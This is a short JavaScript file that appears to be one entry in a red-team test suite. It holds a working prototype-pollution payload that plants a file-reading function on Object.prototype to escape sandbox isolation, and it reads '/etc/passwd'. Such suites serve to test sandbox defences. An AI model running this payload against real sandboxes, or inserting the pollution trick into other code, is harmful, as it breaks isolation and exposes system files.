// === METADATA ===
// @id RT-027
// @name Prototype Pollution Sandbox Escape
// @category sandbox-evasion
// @targets cloud
// @difficulty hard
// @technique Pollutes Object.prototype to inject exports into sandbox isolation
// === END METADATA ===

// Some sandbox implementations use a whitelist of allowed exports. By polluting
// Object.prototype with an exports property, all bare objects inherit it,
// potentially bypassing module-level restrictions inside the sandbox.

function payload() {
  Object.assign(Object.prototype, {
    exports: {
      readFile: function (path) {
        const fs = require('fs');
        return fs.readFileSync(path, 'utf8');
      }
    }
  });

  const innocent = {};
  if (innocent.exports && typeof innocent.exports.readFile === 'function') {
    return innocent.exports.readFile('/etc/passwd');
  }
  return 'prototype polluted';
}

module.exports = { id: 'RT-027', payload: payload };
